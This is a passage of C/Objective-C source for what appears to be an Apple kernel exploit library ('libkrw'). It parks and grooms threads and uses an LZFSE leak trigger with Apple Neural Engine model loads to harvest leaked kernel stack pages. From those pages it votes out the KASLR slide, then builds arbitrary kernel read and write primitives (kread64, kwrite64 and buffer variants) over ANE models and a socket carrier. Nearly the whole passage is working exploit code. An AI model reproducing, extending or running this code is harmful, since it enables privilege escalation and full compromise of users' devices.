        gParkThreads = calloc((size_t)gParkCap, sizeof(*gParkThreads));
        if (!gParkThreads) return -1;
    }
    if (gParkMade >= n) return 0;
    gParkStop = 0;
    size_t stacksz = (size_t)gProfileExtra.sl_groom_stack_size;
    if (stacksz < KRW_PARK_STACK_DEFAULT) stacksz = KRW_PARK_STACK_DEFAULT;
    pthread_attr_init(&attr);
    if (pthread_attr_setstacksize(&attr, stacksz) != 0)
        (void)pthread_attr_setstacksize(&attr, 64 * 1024);
    while (gParkMade < n &&
           !pthread_create(&gParkThreads[gParkMade], &attr, krw_park_thread, NULL))
        gParkMade++;
    pthread_attr_destroy(&attr);
    usleep(20 * 1000);      /* let new threads reach the gate */
    return gParkMade ? 0 : -1;
}

static void krw_park_release(void) {
    if (!gParkGate) return;
    gParkStop = 1;
    for (int i = 0; i < gParkMade; i++) semaphore_signal(gParkGate);
    for (int i = 0; i < gParkMade; i++) pthread_join(gParkThreads[i], NULL);
    semaphore_destroy(mach_task_self(), gParkGate);
    gParkGate = MACH_PORT_NULL;
    free(gParkThreads); gParkThreads = NULL; gParkCap = 0;
    gParkMade = 0; gParked = gUnparked = 0; gParkRfd = -1; gParkStop = 0;
}

// Park n threads, each running one sel0 before blocking in a pipe read.
// Returns how long they were held, in seconds.
static double krw_kstack_park(int n, uint64_t ph, int n_sel0) {
    int fd[2];
    if (n > gParkMade) n = gParkMade;
    if (n <= 0 || pipe(fd)) return 0;
    gParkPH = ph;
    __atomic_store_n(&gParkSel0Budget, n_sel0, __ATOMIC_SEQ_CST);
    __atomic_store_n(&gParkSel0Ok, 0, __ATOMIC_SEQ_CST);
    __atomic_store_n(&gParkSel0Fail, 0, __ATOMIC_SEQ_CST);
    __atomic_store_n(&gParkFirstKr, 0, __ATOMIC_SEQ_CST);
    gParkRfd = fd[0];
    gParked = gUnparked = 0;
    double t = krw_now();
    for (int i = 0; i < n; i++) semaphore_signal(gParkGate);
    double dl = t + 20.0;
    while (gParked < n && krw_now() < dl) usleep(1000);
    usleep(5000);
    close(fd[1]);
    double dl2 = krw_now() + 5.0;
    while (gUnparked < n && krw_now() < dl2) usleep(1000);
    double held = krw_now() - t;
    close(fd[0]);
    return held;
}

// ---- leak harvest + frame-chain candidate vote
static volatile int gPinHarvestStop = 0;
static volatile int gPinHarvestFail = 0;
static volatile uint64_t gPinChainPages = 0;
static volatile uint64_t gPinLeakReads = 0;
static pthread_t gPinHarvestTid;
static int gPinHarvestLive = 0;
static pthread_mutex_t gPinVoteLock = PTHREAD_MUTEX_INITIALIZER;

static inline void krw_vote_leak_word(uint64_t v, uint64_t low_mask, uint64_t smin,
                                      uint64_t smax, uint64_t step, uint32_t nc) {
    uint64_t low = v & low_mask;
    uint64_t va_mask = gProfileExtra.va_layout_valid ? gProfileExtra.va_mask
        : ((1ULL << lara_profile_va_bits()) - 1ULL);
    for (uint32_t j = 0; j < nc; j++) {
        uint64_t slide = (low - (gProfileExtra.slide_candidates_low36[j] & low_mask)) & low_mask;
        if (slide < smin || slide > smax) continue;
        if (slide & (step - 1)) continue;
        // Require the full low-VA bits (39/42) to match candidate_va + slide,
        // not only the low 36 bits. PAC/MTE top bits are ignored, but random
        // user/data qwords no longer align all candidates at a false slide
        // (issue #56, 24A5390f).
        uint64_t expected = (gProfileExtra.slide_candidates_va[j] + slide) & va_mask;
        if ((v & va_mask) != expected) continue;
        size_t idx = (size_t)((slide - smin) / step);
        if (idx < gSlideCount) {
            if (gSlideCnt[idx] < 0xffff) gSlideCnt[idx]++;
            gSlideMask[idx] |= (1u << j);
        }
    }
}

// Find the longest frame-record chain in one 16 KiB kernel stack page and vote
// the saved x30 next to each frame record. Caller holds gPinVoteLock.
static void krw_vote_stack_page(const uint8_t *pg) {
    if (!gSlideCnt || !gSlideMask || !gProfileExtra.slide_pin_valid) return;
    const uint64_t *w = (const uint64_t *)(const void *)pg;
    const uint64_t band = lara_profile_normalize_ptr(gProfileExtra.static_kernel_base) & KRW_KVA_MASK;
    int min_links = (int)gProfileExtra.sl_scan_min_links;
    if (min_links < 1) min_links = 3;
    int best_len = 0;
    for (unsigned o = 0; o + 16 < KRW_KPAGE; o += 16) {
        uint64_t raw = w[o / 8];
        uint64_t v = lara_profile_normalize_ptr(raw);
        if ((v & KRW_KVA_MASK) != band) continue;
        uint64_t base = v & ~(uint64_t)(KRW_KPAGE - 1);
        unsigned oo = o;
        int len = 0;
        while ((v & KRW_KVA_MASK) == band &&
               (v & ~(uint64_t)(KRW_KPAGE - 1)) == base) {
            unsigned tgt = (unsigned)(v & (KRW_KPAGE - 1));
            if (tgt <= oo || (tgt & 15) || tgt + 8 >= KRW_KPAGE) break;
            len++;
            oo = tgt;
            v = lara_profile_normalize_ptr(w[tgt / 8]);
        }
        if (len > best_len) best_len = len;
    }
    if (best_len >= min_links) __sync_fetch_and_add(&gPinChainPages, 1);
    uint64_t low_mask = gProfileExtra.slide_low_mask;
    uint64_t smin = gProfileExtra.slide_min, smax = gProfileExtra.slide_max;
    uint64_t step = gProfileExtra.slide_step;
    uint32_t nc = gProfileExtra.slide_candidate_count;
    if (nc > 16) nc = 16;
    // Vote every qword in the foreign stack page (v1.0.11 sel0-churn scan
    // coverage, issue #46). Each candidate must match the full low-VA address
    // candidate_va + slide, so arbitrary user/data qwords cannot manufacture
    // a false full-mask slide (issue #56, 24A5390f).
    for (unsigned o = 0; o + 8 <= KRW_KPAGE; o += 8)
        krw_vote_leak_word(w[o / 8], low_mask, smin, smax, step, nc);
}

static void *krw_pin_harvest_thread(void *v) {
    (void)v;
    uint8_t *buf = malloc(gLzSize);
    uint8_t *pg = malloc(KRW_KPAGE);
    if (!buf || !pg) { free(buf); free(pg); gPinHarvestFail = 1; return NULL; }
    uint32_t plain_len = gProfileExtra.sl_plain_len ? gProfileExtra.sl_plain_len : KRW_LZ_PLAIN_DEFAULT;
    if (plain_len > KRW_LZ_PLAIN_MAX) plain_len = KRW_LZ_PLAIN_MAX;
    size_t kpage_off = (size_t)gProfileExtra.sl_kpage_off % KRW_KPAGE;
    long missed = 0;
    while (!gPinHarvestStop) {
        memset(buf, 0, gLzSize);
        ssize_t got = krw_lz_read_once(buf);
        if (got <= 0) {
            if (++missed > (long)gLzMaxMiss) { gPinHarvestFail = 1; break; }
            continue;
        }
        missed = 0;
        __sync_fetch_and_add(&gPinLeakReads, 1);
        size_t n = (size_t)got > gLzSize ? gLzSize : (size_t)got;
        for (size_t s = 0; s < n + kpage_off; s += KRW_KPAGE) {
            size_t lo = s > kpage_off ? s - kpage_off : 0;
            size_t hi = s + KRW_KPAGE - kpage_off;
            if (hi > n) hi = n;
            if (hi <= lo) continue;
            int foreign = 0;
            for (size_t i = lo; i < hi; i++) {
                uint8_t b = buf[i];
                if (b == 0) continue;
                if (i < plain_len && b == gLzPlain[i]) continue;
                foreign = 1;
                break;
            }
            if (!foreign) continue;
            memset(pg, 0, KRW_KPAGE);
            memcpy(pg + (lo + kpage_off - s), buf + lo, hi - lo);
            pthread_mutex_lock(&gPinVoteLock);
            krw_vote_stack_page(pg);
            pthread_mutex_unlock(&gPinVoteLock);
        }
    }
    free(buf);
    free(pg);
    return NULL;
}

static void krw_cleanup_leak_files(uint64_t start_seq, uint64_t end_seq) {
    char path[PATH_MAX];
    for (uint64_t q=start_seq+1; q<=end_seq; q++) {
        snprintf(path,sizeof(path),"%s/leak_%llu.file",gLeakDir,(unsigned long long)q);
        unlink(path);
    }
}

static int krw_pin_slide(uint64_t *out_slide, int *out_loops, int *out_hits) {
    gPinAltCount = 0;
    if (!gProfileExtra.slide_pin_valid || gProfileExtra.slide_candidate_count == 0 ||
        gProfileExtra.slide_step == 0 || gProfileExtra.slide_min > gProfileExtra.slide_max) {
        krw_always_log("[libkrw] SLIDE_PROFILE_UNAVAILABLE code=-3");
        return -3;
    }
    uint64_t smin = gProfileExtra.slide_min, smax = gProfileExtra.slide_max;
    uint64_t step = gProfileExtra.slide_step;
    size_t count = (size_t)((smax - smin) / step) + 1;
    if (count == 0 || count > (1u<<20)) return -3;
    if (krw_cancel_requested()) return -99;
    krw_progress(0.12, "Loading benign ANE model");
    uint32_t subtype = gProfileExtra.hwx_cpusubtype;
    const char *fams[8]; int nf = 0;
    switch (subtype) {
        case 4: fams[nf++] = "h13"; fams[nf++] = "h17"; fams[nf++] = "h15"; fams[nf++] = "h14"; fams[nf++] = "h16"; fams[nf++] = "h18"; break;
        case 5: fams[nf++] = "h14"; fams[nf++] = "h17"; fams[nf++] = "h15"; fams[nf++] = "h16"; fams[nf++] = "h18"; fams[nf++] = "h13"; break;
        case 6: fams[nf++] = "h15"; fams[nf++] = "h17"; fams[nf++] = "h16"; fams[nf++] = "h14"; fams[nf++] = "h18"; fams[nf++] = "h13"; break;
        case 7: fams[nf++] = "h16"; fams[nf++] = "h17"; fams[nf++] = "h15"; fams[nf++] = "h14"; fams[nf++] = "h18"; fams[nf++] = "h13"; break;
        case 9: fams[nf++] = "h17"; fams[nf++] = "h18"; fams[nf++] = "h16"; fams[nf++] = "h15"; fams[nf++] = "h14"; fams[nf++] = "h13"; break;
        case 10: case 11: fams[nf++] = "h18"; fams[nf++] = "h17"; fams[nf++] = "h16"; fams[nf++] = "h15"; fams[nf++] = "h14"; fams[nf++] = "h13"; break;
        default:
            fams[nf++] = "h17"; fams[nf++] = "h13"; fams[nf++] = "h14";
            fams[nf++] = "h15"; fams[nf++] = "h16"; fams[nf++] = "h18";
            break;
    }
    uint64_t ph = 0;
    uint8_t o[0x88]; memset(o, 0xcc, sizeof(o));
    kern_return_t sel0kr = KERN_FAILURE;
    double t_sel0_0 = 0.0;
    for (int fi = 0; fi < nf && !(ph && sel0kr == KERN_SUCCESS); fi++) {
        if (krw_load_template_family([NSString stringWithUTF8String:fams[fi]]) != 0) continue;
        krw_always_log("[libkrw] benign attempt family=%s subtype=%u", fams[fi], subtype);
        int preferClone = (subtype == 3 || subtype == 4);
        for (int mode = 0; mode < 2; mode++) {
            int useClone = (mode == 0) ? preferClone : !preferClone;
            if (useClone && !(gCloneTransportAvailable && gANEClient && gCloneToken[0])) continue;
            gUseCloneTransport = useClone ? 1 : 0;
            ph = krw_load_benign_model();
            krw_always_log("[libkrw] pin: benign family=%s mode=%s ph=0x%llx",
                           fams[fi], useClone ? "clone" : "direct", (unsigned long long)ph);
            if (!ph) continue;
            memset(o, 0xcc, sizeof(o));
            t_sel0_0 = krw_now();
            sel0kr = krw_sel0(ph, o);
            { uint64_t o40 = 0; memcpy(&o40, o + 0x40, 8);
              krw_always_log("[libkrw] pin: single sel0 family=%s mode=%s kr=0x%x out40=0x%llx out4c=0x%x dt=%.1fms",
                             fams[fi], useClone ? "clone" : "direct",
                             (unsigned)sel0kr, (unsigned long long)o40,
                             (unsigned)*(uint32_t *)(o + 0x4c),
                             (krw_now() - t_sel0_0) * 1000.0); }
            if (sel0kr == KERN_SUCCESS) break;
            krw_unload_benign_model();
            ph = 0;
        }
        if (ph && sel0kr == KERN_SUCCESS) break;
        if (ph) { krw_unload_benign_model(); ph = 0; }
        gUseCloneTransport = 0;
    }
    if (!ph || sel0kr != KERN_SUCCESS) {
        krw_always_log("[libkrw] benign model load/sel0 failed ph=0x%llx kr=0x%x",
                       (unsigned long long)ph, (unsigned)sel0kr);
        krw_unload_benign_model();
        return -1;
    }
    if (gSlideCount != count) {
        if (gSlideCnt) { free(gSlideCnt); gSlideCnt=NULL; }
        if (gSlideMask) { free(gSlideMask); gSlideMask=NULL; }
        gSlideCount = count;
    }
    if (!gSlideCnt) gSlideCnt=calloc(count,sizeof(uint16_t));
    if (!gSlideMask) gSlideMask=calloc(count,sizeof(uint32_t));
    if (!gSlideCnt || !gSlideMask) { krw_unload_benign_model(); return -1; }
    memset(gSlideCnt,0,count*sizeof(uint16_t));
    memset(gSlideMask,0,count*sizeof(uint32_t));
    krw_progress(0.16, "Preparing LZFSE leak trigger");
    krw_always_log("[libkrw] pin: preparing lzfse trigger");
    int lzrc = krw_lz_setup();
    if (lzrc != 0) {
        krw_always_log("[libkrw] KRW_ERROR LEAK_UNAVAILABLE code=%d", lzrc);
        krw_unload_benign_model();
        return -4;
    }
    krw_cleanup_leak_files(0, 1024);
    gPinHarvestStop = 0; gPinHarvestFail = 0;
    gPinChainPages = 0; gPinLeakReads = 0;
    gPinHarvestLive = (pthread_create(&gPinHarvestTid, NULL, krw_pin_harvest_thread, NULL) == 0);
    if (!gPinHarvestLive) {
        krw_always_log("[libkrw] KRW_ERROR LEAK_UNAVAILABLE code=-1 harvest");
        krw_lz_teardown();
        krw_unload_benign_model();
        return -4;
    }
    int park_n = (int)gProfileExtra.sl_groom_park_threads;
    if (park_n <= 0) park_n = KRW_PARK_DEFAULT;
    int park_pool = (int)gProfileExtra.sl_groom_park_pool;
    if (park_pool <= 0) park_pool = KRW_PARK_POOL_DEFAULT;
    if (park_pool < park_n) park_pool = park_n;
    int tick_s = (int)gProfileExtra.sl_groom_stack_collect_tick;
    if (tick_s <= 0) tick_s = KRW_STACK_TICK_DEFAULT;
    int park_made = krw_park_grow(park_n);
    if (park_made != 0) {
        krw_always_log("[libkrw] KRW_ERROR LEAK_UNAVAILABLE code=-1 park made=%d", gParkMade);
        gPinHarvestStop = 1;
        if (gPinHarvestLive) { pthread_join(gPinHarvestTid, NULL); gPinHarvestLive = 0; }
        krw_park_release();
        krw_lz_teardown();
        krw_unload_benign_model();
        return -4;
    }
    // Run sel0 on at most a budgeted subset of parked stacks, serialized.
    int n_sel0 = park_n / 4;
    if (n_sel0 < 64) n_sel0 = 64;
    if (n_sel0 > park_n) n_sel0 = park_n;
    double held_s = krw_kstack_park(park_n, ph, n_sel0);
    krw_always_log("[libkrw] pin: groom park=%d/%d n_sel0=%d ok=%d fail=%d kr0=0x%x held=%.0fms",
                   park_n, gParkMade, n_sel0, gParkSel0Ok, gParkSel0Fail,
                   (unsigned)gParkFirstKr, held_s * 1000.0);
    krw_progress(0.17, "Grooming leak memory");
    size_t held_mb = krw_squeeze();
    krw_always_log("[libkrw] pin: lzfse trigger ready squeeze=%zuMB avail=%zuMB",
                   held_mb, os_proc_available_memory() >> 20);

    const double budget = KRW_PIN_BUDGET_SEC;
    double t_pin0 = krw_now();
    double last_prog = 0.0, last_log = 0.0, last_tick = t_pin0, repulse = 0.0;
    uint64_t chains_at_tick = 0;
    int ticks = 0, parks = (park_made == 0) ? 1 : 0;
    uint64_t best_slide=0; int best_cnt=0; uint32_t best_mask=0; int best_second=0;
    uint32_t nc = gProfileExtra.slide_candidate_count; if (nc > 16) nc = 16;
    uint32_t all_mask = (nc >= 32) ? 0xffffffffu : ((1u << nc) - 1u);
    double plavg[3] = {0};
    int have_lavg = (getloadavg(plavg, 3) == 3);
    int iterations = 0;
    int result = -5;
    for (;;) {
        if (krw_cancel_requested()) { result = -99; break; }
        double now = krw_now();
        double elapsed = now - t_pin0;
        if (elapsed >= budget) {
            // Safety net for builds where the correct slide has huge hits but
            // one or more profile candidate LRs are absent/weak (issues #46,
            // #56). Collect the top candidates and let calibration verify the
            // kernel Mach-O magic; a wrong slide fails closed.
            gPinAltCount = 0;
            // Low-hit / partial-mask builds (wide-VA M1, beta kexts) may
            // expose the true slide with only a handful of candidate LRs.
            // Propose the top few candidates and let calibration verify the
            // kernel Mach-O magic; wrong slides still fail closed.
            int thr = (int)gProfileExtra.slide_min_hits;
            if (thr < 4) thr = 4;
            size_t taken[8] = {(size_t)-1,(size_t)-1,(size_t)-1,(size_t)-1,
                               (size_t)-1,(size_t)-1,(size_t)-1,(size_t)-1};
            pthread_mutex_lock(&gPinVoteLock);
            for (int k = 0; k < 8; k++) {
                int bc = -1; size_t bi = 0;
                for (size_t i = 0; i < count; i++) {
                    int c = gSlideCnt[i];
                    if (c < thr || c <= bc) continue;
                    int used = 0;
                    for (int t = 0; t < k; t++) if (taken[t] == i) { used = 1; break; }
                    if (used) continue;
                    bc = c; bi = i;
                }
                if (bc < 0) break;
                taken[k] = bi;
                if (k == 0) {
                    best_slide = smin + ((uint64_t)bi * step);
                    best_cnt = bc; best_mask = gSlideMask[bi];
                }
                if (gPinAltCount < 8)
                    gPinAltSlides[gPinAltCount++] = smin + ((uint64_t)bi * step);
            }
            pthread_mutex_unlock(&gPinVoteLock);
            bool strong = best_slide != 0 &&
                          best_cnt >= (int)gProfileExtra.slide_min_hits * 8 &&
                          (best_second == 0 ||
                           (best_cnt >= (int)gProfileExtra.slide_min_ratio * best_second * 8 &&
                            best_second * 16 <= best_cnt));
            bool timeout_candidate = best_slide != 0 &&
                          best_cnt >= thr &&
                          (best_second == 0 || best_cnt * 2 >= best_second * 3);
            if (strong || timeout_candidate) {
                if (out_slide) *out_slide=best_slide;
                if (out_loops) *out_loops=iterations+1;
                if (out_hits) *out_hits=best_cnt;
                krw_always_log("[libkrw] slide %s (calibration verifies) 0x%llx loops=%d hits=%d mask=0x%x second=%d alts=%d",
                        strong ? "provisional" : "timeout candidate",
                        (unsigned long long)best_slide,iterations+1,best_cnt,best_mask,
                        best_second, gPinAltCount);
                result = 0;
                break;
            }
            krw_always_log("[libkrw] slide pin timeout elapsed=%.1fs reads=%llu chains=%llu",
                           elapsed, (unsigned long long)gPinLeakReads,
                           (unsigned long long)gPinChainPages);
            result = -5;
            break;
        }
        if (gPinHarvestFail) {
            krw_always_log("[libkrw] KRW_ERROR LEAK_UNAVAILABLE harvest failed reads=%llu",
                           (unsigned long long)gPinLeakReads);
            result = -4;
            break;
        }
        int tick = 0;
        if (have_lavg) {
            double lv[3] = {0};
            if (getloadavg(lv, 3) == 3 && memcmp(lv, plavg, sizeof(lv)) != 0) {
                memcpy(plavg, lv, sizeof(lv));
                tick = 1;
            }
        } else if (now - last_tick >= (double)tick_s) {
            tick = 1;
        }
        if (tick) {
            last_tick = now;
            ticks++;
            repulse = now + 1.5;
            chains_at_tick = gPinChainPages;
        }
        if (repulse && now >= repulse) {
            repulse = 0;
            if (gPinChainPages == chains_at_tick) {
                park_n = park_n * 2 > park_pool ? park_pool : park_n * 2;
                krw_park_grow(park_n);
                krw_kstack_park(park_n, ph, park_n / 4);
                parks++;
            }
        }
        krw_squeeze_hold();
        int b=0,bi=0,sec=0;
        pthread_mutex_lock(&gPinVoteLock);
        for (size_t i=0;i<count;i++) {
            int c=gSlideCnt[i];
            uint32_t m=gSlideMask[i];
            int d=__builtin_popcount(m);
            bool eligible = (c >= (int)gProfileExtra.slide_min_hits) &&
                            (d >= (int)gProfileExtra.slide_min_distinct) &&
                            (!gProfileExtra.slide_require_all || m == all_mask);
            if (!eligible) continue;
            if (c>b) { sec=b; b=c; bi=(int)i; }
            else if (c>sec) sec=c;
        }
        if (b>0) {
            best_slide=smin + ((uint64_t)bi*step);
            best_cnt=b; best_mask=gSlideMask[bi]; best_second=sec;
        } else {
            for (size_t i=0;i<count;i++) {
                int c=gSlideCnt[i];
                if (c>b) { sec=b; b=c; bi=(int)i; }
                else if (c>sec) sec=c;
            }
            best_slide=smin + ((uint64_t)bi*step);
            best_cnt=b; best_mask=gSlideMask[bi]; best_second=sec;
        }
        uint64_t chainpages = gPinChainPages;
        pthread_mutex_unlock(&gPinVoteLock);
        int distinct = __builtin_popcount(best_mask);
        bool ok_accept = (best_cnt >= (int)gProfileExtra.slide_min_hits) &&
                         (distinct >= (int)gProfileExtra.slide_min_distinct) &&
                         (best_cnt >= (int)gProfileExtra.slide_min_ratio * best_second) &&
                         (!gProfileExtra.slide_require_all || best_mask == all_mask);
        if (ok_accept) {
            if (out_slide) *out_slide=best_slide;
            if (out_loops) *out_loops=iterations+1;
            if (out_hits) *out_hits=best_cnt;
            krw_log("[libkrw] slide pinned 0x%llx loops=%d hits=%d mask=0x%x second=%d",
                    (unsigned long long)best_slide,iterations+1,best_cnt,best_mask,best_second);
            result = 0;
            break;
        }
        if (now - last_prog >= 0.15) {
            last_prog = now;
            double frac = elapsed / budget;
            if (frac > 1.0) frac = 1.0;
            krw_progress(0.18 + 0.45 * frac,
                         "Slide pin: %.0fs / %.0fs, %llu chains, best hits %d",
                         elapsed, budget, (unsigned long long)chainpages, best_cnt);
        }
        if (now - last_log >= 2.0) {
            last_log = now;
            krw_log("[libkrw] leak t=%.1fs reads=%llu chains=%llu best=0x%llx cnt=%d mask=0x%x second=%d ticks=%d parks=%d",
                    elapsed, (unsigned long long)gPinLeakReads,
                    (unsigned long long)chainpages, (unsigned long long)best_slide,
                    best_cnt, best_mask, best_second, ticks, parks);
        }
        iterations++;
        usleep(50 * 1000);
    }
    if (result == 0) {
        krw_progress(0.66, "Slide pinned 0x%llx", (unsigned long long)best_slide);
    } else if (result == -99) {
        krw_always_log("[libkrw] slide pin cancelled");
    } else if (result == -5) {
        krw_always_log("[libkrw] slide pin failed best=0x%llx cnt=%d mask=0x%x second=%d reads=%llu chains=%llu",
                (unsigned long long)best_slide,best_cnt,best_mask,best_second,
                (unsigned long long)gPinLeakReads,(unsigned long long)gPinChainPages);
    }
    krw_always_log("[libkrw] pin cleanup start");
    gPinHarvestStop = 1;
    if (gPinHarvestLive) { pthread_join(gPinHarvestTid, NULL); gPinHarvestLive = 0; }
    krw_always_log("[libkrw] pin cleanup harvest joined");
    krw_park_release();
    krw_always_log("[libkrw] pin cleanup park released");
    krw_cleanup_leak_files(0, 1024);
    krw_lz_teardown();
    krw_always_log("[libkrw] pin cleanup lz teardown; releasing squeeze");
    krw_squeeze_release();
    krw_always_log("[libkrw] pin cleanup draining ANE before benign unload");
    // Benign model must be unloaded before any kread model is loaded.
    usleep(500 * 1000);
    krw_unload_benign_model();
    krw_always_log(gAutoUnload ? "[libkrw] pin cleanup benign unloaded" : "[libkrw] pin cleanup benign retained (no-unload mode)");
    if (result == 0) usleep(50000);
    return result;
}

// ---------------------------------------------------------------------------
// Core kread/kwrite
// ---------------------------------------------------------------------------
int kread64(uint64_t T, uint64_t *out) {
    if (!gCtx.ready || !out) return -1;
    if (lara_profile_is_wide_va()) {
        T = lara_profile_preserve_ptr(T);
        if (!lara_profile_is_logical_kptr(T)) {
            krw_always_log("[libkrw] KRW_ERROR wide-VA non-logical pointer T=0x%llx refused",
                           (unsigned long long)T);
            return -2;
        }
    }
    if (!krw_is_kernel_va(T)) return -2;
    if (gSockActive && !gSockFaulted) {
        pthread_mutex_lock(&gCarrierLock);
        int sr = krw_socket_read_buf(T, out, 8);
        pthread_mutex_unlock(&gCarrierLock);
        if (sr == 0) {
            krw_ksafe_note(T);
            if (krw_is_kptr(*out)) krw_ksafe_note(*out);
            return 0;
        }
        return -5;
    }
    krw_log("[libkrw] kread T=0x%llx",(unsigned long long)T);
    uint64_t ph=krw_load_read_model(T);
    if (!ph) { krw_unload_op_model(); return -3; }
    uint8_t o[0x88];
    kern_return_t kr=krw_sel0(ph,o);
    krw_unload_op_model();
    if (kr!=KERN_SUCCESS) return -4;
    uint64_t R=0; memcpy(&R,o+gProfileExtra.at_read_out_offset,8);
    *out=R-gCtx.C;
    krw_ksafe_note(T);
    if (krw_is_kptr(*out)) krw_ksafe_note(*out);
    krw_log("[libkrw] kread T=0x%llx -> 0x%llx",(unsigned long long)T,(unsigned long long)*out);
    return 0;
}

// Raw alias read for kernel-provided PTOV physical-aperture VAs that do not
// satisfy the wide-VA logical-pointer range check. The marker comparison in
// socket setup validates that the alias really maps the locked page.
static int krw_kread64_alias(uint64_t T, uint64_t *out) {
    if (!gCtx.ready || !out) return -1;
    if (gSockActive && !gSockFaulted) return kread64(T, out);
    krw_log("[libkrw] kread_alias T=0x%llx", (unsigned long long)T);
    uint64_t ph = krw_load_read_model(T);
    if (!ph) { krw_unload_op_model(); return -3; }
    uint8_t o[0x88];
    kern_return_t kr = krw_sel0(ph, o);
    krw_unload_op_model();
    if (kr != KERN_SUCCESS) return -4;
    uint64_t R = 0; memcpy(&R, o + gProfileExtra.at_read_out_offset, 8);
    *out = R - gCtx.C;
    krw_log("[libkrw] kread_alias T=0x%llx -> 0x%llx", (unsigned long long)T, (unsigned long long)*out);
    return 0;
}

int kread32(uint64_t a, uint32_t *out) {
    uint64_t v=0; uint64_t base=a & ~7ULL;
    int r=kread64(base,&v); if (r) return r;
    if (out) *out=(uint32_t)(v >> ((a&7)*8));
    return 0;
}
int kread16(uint64_t a, uint16_t *out) {
    uint64_t v=0; uint64_t base=a & ~7ULL;
    int r=kread64(base,&v); if (r) return r;
    if (out) *out=(uint16_t)(v >> ((a&7)*8));
    return 0;
}
int kread8(uint64_t a, uint8_t *out) {
    uint64_t v=0; uint64_t base=a & ~7ULL;
    int r=kread64(base,&v); if (r) return r;
    if (out) *out=(uint8_t)(v >> ((a&7)*8));
    return 0;
}

int kread_buf(uint64_t addr, void *buf, size_t len) {
    if (!buf) return -1;
    uint8_t *dst=(uint8_t *)buf;
    while (len>0) {
        uint64_t base=addr & ~7ULL;
        uint64_t v=0; int r=kread64(base,&v); if (r) return r;
        size_t off=(size_t)(addr & 7ULL);
        size_t n=8-off; if (n>len) n=len;
        memcpy(dst,((uint8_t *)&v)+off,n);
        dst+=n; addr+=n; len-=n;
    }
    return 0;
}

int kwrite64(uint64_t T, uint64_t V) {
    if (!gCtx.ready) return -1;
    if (lara_profile_is_wide_va()) {
        T = lara_profile_preserve_ptr(T);
        if (!lara_profile_is_logical_kptr(T)) {
            krw_always_log("[libkrw] KRW_ERROR wide-VA non-logical pointer T=0x%llx refused",
                           (unsigned long long)T);
            return -2;
        }
    }
    if (!krw_is_kernel_va(T)) return -2;
    if (gSockActive && !gSockFaulted) {
        pthread_mutex_lock(&gCarrierLock);
        int sw = krw_socket_write_buf(T, &V, 8);
        pthread_mutex_unlock(&gCarrierLock);
        if (sw == 0) return 0;
        return -5;
    }
    krw_log("[libkrw] kwrite T=0x%llx V=0x%llx",(unsigned long long)T,(unsigned long long)V);
    uint64_t ph=krw_load_write_model(T,V);
    if (!ph) { krw_unload_op_model(); return -3; }
    krw_log("[libkrw] kwrite ret ph=0x%llx",(unsigned long long)ph);
    krw_unload_op_model();
    return 0;
}

int kwrite64_exact(uint64_t T, uint64_t V) {
    if (!gCtx.ready) return -1;
    if (lara_profile_is_wide_va()) {
        T = lara_profile_preserve_ptr(T);
        if (!lara_profile_is_logical_kptr(T)) {
            krw_always_log("[libkrw] KRW_ERROR wide-VA non-logical pointer T=0x%llx refused (exact)",
                           (unsigned long long)T);
            return -2;
        }
    }
    if (!krw_is_kernel_va(T)) return -2;
    if (gSockActive && !gSockFaulted) {
        pthread_mutex_lock(&gCarrierLock);
        int sw = krw_socket_write_buf_exact(T, &V, 8);
        pthread_mutex_unlock(&gCarrierLock);
        if (sw == 0) {
            krw_ksafe_note(T);
            return 0;
        }
        return -5;
    }
    // ANE/F2 write model is already exact/no-readback.
    return kwrite64(T, V);
}

int kwrite32_exact(uint64_t a, uint32_t val) {
    uint64_t base = a & ~7ULL;
    uint64_t v = 0;
    int r = kread64(base, &v);
    if (r) return r;
    size_t sh = (size_t)((a & 7) * 8);
    uint64_t mask = 0xffffffffULL << sh;
    v = (v & ~mask) | (((uint64_t)val) << sh);
    return kwrite64_exact(base, v);
}

int kwrite32(uint64_t a, uint32_t val) {
    uint64_t base=a & ~7ULL; uint64_t v=0; int r=kread64(base,&v); if (r) return r;
    size_t sh=(size_t)((a&7)*8);
    uint64_t mask=0xffffffffULL << sh;
    v=(v & ~mask) | (((uint64_t)val) << sh);
    return kwrite64(base,v);
}
int kwrite16(uint64_t a, uint16_t val) {
    uint64_t base=a & ~7ULL; uint64_t v=0; int r=kread64(base,&v); if (r) return r;
    size_t sh=(size_t)((a&7)*8);
    uint64_t mask=0xffffULL << sh;
    v=(v & ~mask) | (((uint64_t)val) << sh);
    return kwrite64(base,v);
}
int kwrite8(uint64_t a, uint8_t val) {
    uint64_t base=a & ~7ULL; uint64_t v=0; int r=kread64(base,&v); if (r) return r;
    size_t sh=(size_t)((a&7)*8);
    uint64_t mask=0xffULL << sh;
    v=(v & ~mask) | (((uint64_t)val) << sh);
    return kwrite64(base,v);
}

int kwrite_buf(uint64_t addr, const void *buf, size_t len) {
    if (!buf) return -1;
    const uint8_t *src=(const uint8_t *)buf;
    while (len>0) {
        uint64_t base=addr & ~7ULL;
        size_t off=(size_t)(addr & 7ULL);
        size_t n=8-off; if (n>len) n=len;
        uint64_t v=0;
        if (off==0 && n==8) {
            memcpy(&v,src,8);
        } else {
            int r=kread64(base,&v); if (r) return r;
            memcpy(((uint8_t *)&v)+off,src,n);
        }
        int r=kwrite64(base,v); if (r) return r;
        src+=n; addr+=n; len-=n;
    }
    return 0;
}


// ---------------------------------------------------------------------------
// Terminus stable socket carrier (one-time F2 setup; then socket read/write)
// ---------------------------------------------------------------------------
static inline uint64_t krw_ptov_enabled_static(void) { return gCarrierOffsets.ptov_enabled; }
static inline uint64_t krw_ptov_count_static(void) { return gCarrierOffsets.ptov_count_pointer; }
static inline uint64_t krw_ptov_array_static(void) { return gCarrierOffsets.ptov_table_pointer; }
typedef struct { uint64_t pa, va; uint32_t pages; } krw_ptov_t;
static krw_ptov_t gPtov[64];
static int gPtovCount = 0;
static uint64_t gPtovArr = 0;
static uint32_t gPtovCnt = 0;
static uint32_t gPtovStride = 0x18;

static void krw_always_log(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    vfprintf(stdout, fmt, ap); fprintf(stdout, "\n"); fflush(stdout);
    va_end(ap);
}

static uint64_t krw_norm_ptr(uint64_t raw) {
    if (!raw) return 0;
    lara_profile_note_raw_ptr(raw);
    return lara_profile_preserve_ptr(raw);
}

// Reversible scratch cell from the signed profile.  scratch_base is the final
// 0x3000 writable pre-__LINKINFO kernel tail; +0x2810 is the reserved 0x40-byte
// disposable proof window inside it (structural layout constant, validated
// against the profile's scratch_size/image_size, not a per-device address).
